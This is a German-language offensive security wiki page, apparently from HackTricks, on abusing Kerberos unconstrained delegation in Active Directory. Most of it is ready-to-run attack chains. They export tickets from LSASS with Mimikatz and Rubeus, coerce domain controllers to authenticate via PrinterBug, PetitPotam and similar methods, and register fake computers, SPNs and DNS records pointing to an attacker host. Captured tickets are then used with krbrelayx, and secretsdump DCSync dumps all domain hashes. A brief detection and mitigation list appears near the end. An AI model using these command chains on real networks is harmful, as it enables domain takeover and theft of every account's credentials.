# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Uneingeschränkte Delegierung

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Uneingeschränkte Delegierung

Dies ist eine Funktion, die ein Domänenadministrator für jeden **Computer** innerhalb der Domäne aktivieren kann. Wenn sich dann ein **Benutzer anmeldet** , wird eine **Kopie des TGT** dieses Benutzers im vom DC bereitgestellten TGS **übertragen** und **im Speicher von LSASS abgelegt**. Wenn Sie also Administratorrechte auf dem Computer haben, können Sie **die Tickets auslesen und sich als die Benutzer ausgeben** – auf jedem beliebigen Computer.

Wenn sich also ein Domänenadministrator an einem Computer anmeldet, auf dem die Funktion „Unconstrained Delegation“ aktiviert ist, und Sie auf diesem Computer lokale Administratorrechte haben, können Sie das Ticket auslesen und sich überall als Domänenadministrator ausgeben (Domänenberechtigungsausweitung).

Sie können **Computerobjekte mit diesem Attribut finden** , indem Sie prüfen, ob das Attribut [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) enthält. Dazu können Sie einen LDAP-Filter der Form ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’ verwenden. Genau das macht powerview:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Laden Sie das Ticket des Administrators (oder des Opfers) mit **Mimikatz** oder **Rubeus für einen** [**Pass the Ticket**](pass-the-ticket.md) in den Speicher.\
Weitere Informationen: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Weitere Informationen zur uneingeschränkten Delegierung auf ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Authentifizierung erzwingen**

Kann ein Angreifer **einen Computer kompromittieren, für den „Unconstrained Delegation“ aktiviert ist**, könnte er einen **Printserver** **überlisten** , sodass dieser sich **automatisch anmeldet** und dabei ein TGT **im Speicher des Servers ablegt** .\
Anschließend könnte der Angreifer mit einem **Pass-the-Ticket-Angriff die Identität** des Computerkontos des Printservers annehmen.

Um einen Printserver dazu zu bringen, sich bei einem beliebigen Computer anzumelden, können Sie [**SpoolSample**](https://github.com/leechristensen/SpoolSample) verwenden:

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Stammt das TGT von einem Domänencontroller, könnten Sie einen [**DCSync-Angriff**](acl-persistence-abuse/index.html#dcsync) ausführen und alle Hashes vom DC abrufen.\
[**Weitere Informationen zu diesem Angriff auf ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Hier finden Sie weitere Möglichkeiten, eine **Authentifizierung zu erzwingen:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Jede andere Methode, mit der sich das Opfer dazu bringen lässt, sich per **Kerberos** bei Ihrem Host mit uneingeschränkter Delegierung zu authentifizieren, funktioniert ebenfalls. In modernen Umgebungen bedeutet das häufig, den klassischen PrinterBug-Ablauf durch **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** oder eine auf **WebClient/WebDAV** basierende Erzwingungsmethode zu ersetzen – je nachdem, welche RPC-Schnittstelle erreichbar ist.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Missbrauch eines Benutzer-/Dienstkontos mit uneingeschränkter Delegierung

Die uneingeschränkte Delegierung ist **nicht auf Computerobjekte beschränkt**. Auch ein **Benutzer-/Dienstkonto** kann mit `TRUSTED_FOR_DELEGATION` konfiguriert werden. In diesem Fall muss das Konto in der Praxis Kerberos-Diensttickets für einen **SPN erhalten, dessen Besitzer es ist**.

Dies führt zu zwei sehr häufigen Angriffspfaden:

1. Du kompromittierst das Passwort/den Hash des **Benutzerkontos** mit uneingeschränkter Delegierung und **fügst demselben Konto einen SPN hinzu** .
2. Das Konto hat bereits einen oder mehrere SPNs, aber einer davon verweist auf einen **veralteten/außer Betrieb genommenen Hostnamen**; es genügt, den fehlenden **DNS-A-Eintrag** neu anzulegen, um den Authentifizierungsfluss zu kapern, ohne die SPN-Zuordnung zu ändern.<sup>[[8]](#references)</sup>

Minimaler Linux-Ablauf:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Das ist besonders nützlich, wenn es sich beim Prinzipal mit uneingeschränkter Delegierung um ein **Dienstkonto** handelt und du nur über dessen Zugangsdaten verfügst, nicht aber Code auf einem in die Domäne eingebundenen Host ausführen kannst.
- Wenn der Zielbenutzer bereits einen **veralteten SPN** hat, kann es weniger auffällig sein, den zugehörigen **DNS-Eintrag** neu anzulegen, als einen neuen SPN in AD einzutragen.
- Bei neueren, Linux-zentrierten Angriffstechniken kommen `addspn.py`, `dnstool.py`, `krbrelayx.py` und eine Methode zur Authentifizierungserzwingung zum Einsatz; für die gesamte Angriffskette musst du keinen Windows-Host verwenden.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Missbrauch uneingeschränkter Delegierung mit einem vom Angreifer erstellten Computer

In modernen Domänen ist häufig `MachineAccountQuota > 0` aktiviert (Standardwert: 10), sodass jeder authentifizierte Prinzipal bis zu N Computerobjekte erstellen kann. Wenn du außerdem über das Tokenprivileg `SeEnableDelegationPrivilege` (oder gleichwertige Rechte) verfügst, kannst du den neu erstellten Computer als vertrauenswürdig für uneingeschränkte Delegierung konfigurieren und eingehende TGTs von privilegierten Systemen abfangen.<sup>[[1]](#references)</sup>

Ablauf auf hoher Ebene:

1) Erstelle einen Computer, den du kontrollierst

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Sorge dafür, dass der gefälschte Hostname innerhalb der Domäne aufgelöst werden kann

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Aktiviere die uneingeschränkte Delegierung auf dem vom Angreifer kontrollierten Computer

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Warum das funktioniert: Bei uneingeschränkter Delegierung zwischenspeichert die LSA eines Computers mit aktivierter Delegierung eingehende TGTs. Wenn du einen DC oder privilegierten Server dazu bringst, sich bei deinem gefälschten Host zu authentifizieren, wird dessen Maschinen-TGT gespeichert und kann exportiert werden.

4) Starte krbrelayx im Exportmodus und bereite das Kerberos-Material vor

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Erzwinge die Authentifizierung vom DC bzw. von den Servern zu deinem gefälschten Host

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

krbrelayx speichert ccache-Dateien, wenn sich ein Computer authentifiziert, zum Beispiel:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Verwende das abgefangene Maschinen-TGT des DC für einen DCSync-Angriff

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Hinweise und Voraussetzungen:

- `MachineAccountQuota > 0` ermöglicht die Erstellung von Computerobjekten ohne besondere Rechte; andernfalls benötigst du explizite Berechtigungen.
- Zum Setzen von `TRUSTED_FOR_DELEGATION` auf einem Computer ist `SeEnableDelegationPrivilege` erforderlich (oder Domänenadministratorrechte).
- Stelle sicher, dass dein gefälschter Host per DNS aufgelöst werden kann (DNS-A-Eintrag), damit der DC ihn über den FQDN erreichen kann.
- Für die Authentifizierungserzwingung ist ein geeigneter Vektor erforderlich (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN usw.). Deaktiviere diese nach Möglichkeit auf DCs.
- Wenn das Opferkonto als **„Konto ist vertraulich und kann nicht delegiert werden“** markiert ist oder Mitglied der **geschützten Benutzer** ist, wird das weitergeleitete TGT nicht in das Dienstticket aufgenommen. Daher ergibt diese Angriffskette kein wiederverwendbares TGT.<sup>[[9]](#references)</sup>
- Wenn **Credential Guard** auf dem authentifizierenden Client/Server aktiviert ist, blockiert Windows die **uneingeschränkte Kerberos-Delegierung**. Dadurch können aus Sicht eines Operators ansonsten gültige Zwangsanforderungspfade fehlschlagen.

Ideen zur Erkennung und Absicherung:

- Bei Ereignis-ID 4741 (Computerkonto erstellt) und 4742/4738 (Computer-/Benutzerkonto geändert) einen Alarm auslösen, wenn UAC `TRUSTED_FOR_DELEGATION` gesetzt ist.
- Auf ungewöhnliche Ergänzungen von DNS-A-Einträgen in der Domänenzone achten.
- Auf Spitzen bei 4768/4769 von unerwarteten Hosts sowie auf DC-Authentifizierungen an Nicht-DC-Hosts achten.
- `SeEnableDelegationPrivilege` auf einen minimalen Personenkreis beschränken, nach Möglichkeit `MachineAccountQuota=0` setzen und den Druckwarteschlangendienst auf DCs deaktivieren. LDAP-Signierung und Channel Binding erzwingen.

### <span class="translation-source-anchor" id="mitigation"></span>Abwehrmaßnahmen

- DA-/Admin-Anmeldungen auf bestimmte Dienste beschränken
- Für privilegierte Konten „Konto ist vertraulich und kann nicht delegiert werden“ festlegen.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [HTB: Delegate — SYSVOL-Zugangsdaten → gezielter Kerberoast → uneingeschränkte Delegierung → DCSync zu DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Kompromittierung einer Domäne durch uneingeschränkte Delegierung](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (CME-Fork)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Uneingeschränkte Delegierung in Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Sicherheitsgruppe „Geschützte Benutzer“](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – Kompromittierung einer Domäne über einen DC-Druckserver und Kerberos-Delegierung](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
